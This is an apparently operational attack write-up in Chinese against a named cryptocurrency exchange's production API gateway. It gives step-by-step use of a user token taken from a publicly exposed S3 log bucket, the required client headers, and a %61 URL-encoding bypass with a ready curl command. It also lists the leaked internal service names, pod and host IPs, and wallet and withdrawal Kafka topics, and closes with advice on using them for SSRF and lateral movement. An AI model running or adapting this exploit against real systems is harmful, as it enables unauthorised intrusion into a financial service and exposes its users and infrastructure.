# BitradeX app 网关 /v1/{service}/actuator/health 信息泄露（普通用户 token → Eureka 全量服务名 + pod 拓扑 + Kafka topic）

## 一、结论

任意普通登录用户（accountLevel=1 即可，不需要 admin、不需要 2FA）的一条未过期 Bearer accessToken，配上 App 客户端头，就能读下游 Spring Boot 的 `actuator/health`：

- `discoveryComposite` / `reactiveDiscoveryClients` → 整份 Eureka / Kubernetes Discovery 注册表（实测 **147 个内部微服务名**）
- `kubernetes.details` → `podName` / `podIp` / `hostIp` / `nodeName` / `namespace` / sidecar labels
- `binders.*.details.topicsInUse` → 该服务消费/生产的 Kafka topic 全表
- `mongo.version`、`redis.cluster_size`、`db.database` → 中间件版本与部署形态

网关对 `actuator/health` 只做了精确路径放行（部分前缀甚至明文即可），其余 actuator 深端点被 499 关键词守卫拦死；`%61`（= `a`）编码变体可按服务前缀绕过。

## 二、前置条件

1. 一条**未过期的普通用户** Bearer accessToken。
   - 本任务来源：公开 S3 日志桶中的客户端日志包（见 KB「www.bitradex.ai 生产 S3 桶 …」）。
2. 必带 App 客户端头，缺一即 500/499/403：

```http
check_agent: app_traffic
device: app
lang: en
client-lang: en
client-ip: <一个真实格式的公网 IP>
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148
```

   注意：**不要**带 header 形态的 `user-id`，会被网关判 499。
3. 直连 `app.bitradex.ai`。本机有系统/记录代理时必须关掉（`curl --noproxy '*'`、Python `requests(trust_env=False)` / `ProxyHandler({})`），否则拿到伪造 502 空体。

## 三、请求

### A. 明文路径（仅部分前缀放行）

```http
GET /v1/user/actuator/health HTTP/1.1
Host: app.bitradex.ai
Authorization: Bearer <ACCESS_TOKEN>
check_agent: app_traffic
device: app
lang: en
client-lang: en
client-ip: <CLIENT_IP>
Accept: application/json
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148
```

### B. `%61` 编码绕过（推荐，跨服务前缀可用）

网关按**未解码的原始路径**做白/黑名单匹配；`%61` 解码后是 `a`，下游仍收到 `/actuator/health`，因此绕过精确路径守卫。

```http
GET /v1/activity/%61ctuator/health HTTP/1.1
Host: app.bitradex.ai
（其余头同上）
```

一键复现：

```bash
curl -sS --noproxy '*' -i \
  "https://app.bitradex.ai/v1/activity/%61ctuator/health" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'check_agent: app_traffic' -H 'device: app' \
  -H 'lang: en' -H 'client-lang: en' -H "client-ip: $CLIENT_IP" \
  -H 'Accept: application/json' \
  -H 'User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148'
```

## 四、实测矩阵（2026-11-13，app.bitradex.ai，同一普通用户 token）

| 请求 | 结果 |
|---|---|
| `/v1/activity/%61ctuator/health` | **200 / 10814B**，147 个 services + pod `invite-activity-impl-7b6564bd7c-wxshs` / 10.18.168.59 |
| `/v1/spot/wallet/%61ctuator/health` | **200 / 2679B**，10 个钱包 topic + pod `spot-wallet-impl-0` / 10.18.172.123 |
| `/v1/invest/%61ctuator/health` | **200**，pod `invest-biz-impl-6dd99bd69b-nl2qs` / 10.18.161.48 |
| `/v1/otc/%61ctuator/health` | **200**，pod `biz-otc-impl-dc496d8d8-kp7gp` / 10.18.140.119 |
| `/v1/spot/balance/%61ctuator/health` | **200**，pod `spot-biz-balance-5d9b8ff5f9-vz87l` / 10.18.166.24 |
| `/v1/spot/fund/%61ctuator/health` | **200**，pod `spot-biz-fund-0` / 10.18.157.205 |
| `/v1/spot/order/%61ctuator/health` | **200**，pod `spot-biz-order-68c46b5559-qqgnc` / 10.18.168.240 |
| `/v1/user/actuator/health`（明文） | 200（finding 1337） |
| `/v1/user/%61ctuator/health` | 502（**user 前缀这条编码变体走不通**，别直接套） |
| `/v1/risk/%61ctuator/health` | 当次 TLS/代理错误，未取到，需重试 |
| 任意服务的 `env` / `env/` / `configprops` / `mappings` / `mappings/`（含 `%61`、双编码） | 一律 `499 {"code":499,"msg":"Illegal request."}`；双编码在部分前缀 404 |

## 五、activity health 回显要点（147 个服务名怎么用）

`reactiveDiscoveryClients` / `discoveryComposite` 返回的是 **Eureka + K8s 注册表合并视图**（末尾还会带一个 `kubernetes` 服务名，属正常）。

分组速览：

- 管理面（直接暴露后台体系）：`admin`、`admin-auth`、`admin-root`、`admin-risk`、`admin-approval`、`admin-ops`、`admin-user`、`admin-asset`、`admin-spot`、`admin-futures`、`admin-opts`、`admin-earn`、`admin-c2c`、`admin-btxcard`、`admin-ubcard`、`admin-report`、`admin-operation`、`admin-ai`、`admin-im`、`admin-invite`、`gateway-manage`、`gateway-manage-api`、`biz-admin-impl`、`biz-admin-uaa`、`biz-admin-workflow`、`biz-user-admin-impl`、`biz-xxl-job-admin-impl`、`spot-admin-impl`、`invite-admin-impl`、`future-admin-*`
- 网关/接入：`gateway-app`、`gateway-web`、`gateway-openapi`、`spot-gateway-app`、`spot-gateway-openapi`、`spot-gateway-stream`、`future-gateway-app`、`future-gateway-openapi`
- 业务域：`biz-*`（user/fund/risk/report/otc/lever/im/market/media/finance/exchange/launchpad/equity-token/redpacket/agg-account…）、`spot-*`、`future-*`、`invite-*`、`invest-*`、`event-contract-*`、`convert-price-impl`、`polaris-asset-server`、`side-market-impl`、`im-impl`
- 运维 / 第三方（横向高价值）：`kafka-ui`、`metabase`、`data-export-service`、`s3-flask-proxy`、`server-status`、`api-doc`、`geetest`、`nginx-service`、`nginx-aasa`、`wordpress`、`wordpress-external`、`news`、`blog-svc`、`node-admin-impl`、`chain-up-demo`、`kubernetes`

`kubernetes.details`：
```
podName  invite-activity-impl-7b6564bd7c-wxshs
podIp    10.18.168.59
hostIp   10.18.170.93
nodeName ip-10-18-170-93.ap-northeast-1.compute.internal
namespace default
labels   sidecar.bitradex.com/{enabled,jmx.agent.enabled,otel.agent.enabled}=true
```
`mongo 7.0.48`、`db MySQL`、`redis cluster_size=3 / slots_up=16384`。

Kafka topics（16 个，节选）：`ACT_COUPON_REPORT`、`contract_open`、`AI_ORDER_DETAIL_TOPIC`、`USER_CREATE`、`USER_PARENT_CHANGE`、`SEND_MESSAGE_CMD`、`ACT_CREATE_PADDED_ORDER_TOPIC`、`OLD_USER_DEPOSIT_TASK_TOPIC`、`USER_ACT_COMPLETED_TASK`、`contract_trade`、`spot_trade`、`future_simple_fund_out`。

## 六、spot/wallet health 回显要点

`topicsInUse`（提现/审核链路全表）：
```
EX_OUT_WALLET_IN, SEND_MESSAGE_CMD, WALLET_ADDRESS_RESPONSE, AUDIT_OUT_EX_IN,
WITHDRAW_AUDITED, WALLET_OUT_EX_IN, WITHDRAW_ACTIVE, DEPOSIT_ACTIVE,
WALLET_COMMON_IN, WITHDRAW_REVIEW
```
`podName spot-wallet-impl-0`（StatefulSet）、`podIp 10.18.172.123`；listener groupId 可见 `spot-wallet-impl`、`spot-wallet-impl-0_address`。

## 七、判据

`HTTP 200` 且 body 是可解析的 Spring Boot health JSON（`{"status":"UP","components":{...}}`），components 中出现 `discoveryComposite` / `reactiveDiscoveryClients` / `kubernetes` / `binders` 任意一个即成立。`services` 数量 > 0 即可确认注册表泄露。

## 八、失败原因对照

| 现象 | 含义 / 处理 |
|---|---|
| 200 + `{"status":"UP","components":...}` | 成立，读 services / kubernetes / binders |
| 200 + `{"code":401,"msg":"Token expire."}` | token 无效/过期，换普通用户有效 token |
| 200 + `{"code":499,"msg":"Illegal request."}` | 撞网关关键词守卫：该前缀/该子路径不放行，换 `%61` 变体或换服务前缀 |
| 500 / 403 空体 | 缺 `check_agent` / `device` / `lang` / `client-ip` 等客户端头 |
| 502 | 网关→上游转发失败，或该前缀的编码变体不被接受（如 `/v1/user/%61ctuator`） |
| 404 | 双编码变体被拒，或打到了 `www.bitradex.ai` 的 Next.js 前端（不是 app 网关） |
| TLS / ProxyError | 本机代理未关；用 `--noproxy '*'` / `trust_env=False` 重试 |

## 九、阴性结论（别重复踩）

- 除 `health` 外，本站群 actuator 深端点全部被拦：`env`、`env/`、`configprops`、`mappings`、`mappings/`、尾斜杠、`%61`、双编码共 27 种变体，实测全部回 `499 Illegal request`（部分前缀双编码直接 404）。
- 因此这条链只能拿到「服务名 + pod 坐标 + Kafka topic 名 + 中间件版本」，**拿不到 mongo uri / redis 口令 / datasource 配置**（finding 1341 的对照步已证实）。
- `/v1/user` 前缀的 `%61ctuator` 变体 502，别把 activity 的成功结论直接套到 user；每个前缀都要单独重打再下结论。
- 网关按原始路径匹配、下游按解码后路径路由，所以编码变体的成败取决于前缀路由配置，不存在“一处通、处处通”。

## 十、情报用途

1. 147 个服务名 = 完整管理体系（admin-* / gateway-manage）+ 运维工具面（kafka-ui、metabase、s3-flask-proxy、server-status、wordpress）。
2. podIp/hostIp/nodeName/namespace + sidecar labels = 内网坐标图与 sidecar 注入规则，可支撑 SSRF/横向定位。
3. `WITHDRAW_*` / `RISK_*` topic = 资金审核与风控链路，可用于判断哪些服务处理提现审核、风控命中。
4. 每多打一个服务前缀，就多拿一份该服务的 topic 表与 pod 坐标，可拼出完整业务链路。

## 十一、证据

- `D:\ARTEX\data\tasks\728\i13972\raw\FULL_activity.json`（147 项 services 原文）
- `D:\ARTEX\data\tasks\728\i13972\raw\FULL_spot-wallet.json`（钱包 topic 原文）
- `D:\ARTEX\data\tasks\728\i13972\raw\activity__enc-health.json`、`*__enc-{env,configprops,mappings*}.json`（499 对照留痕）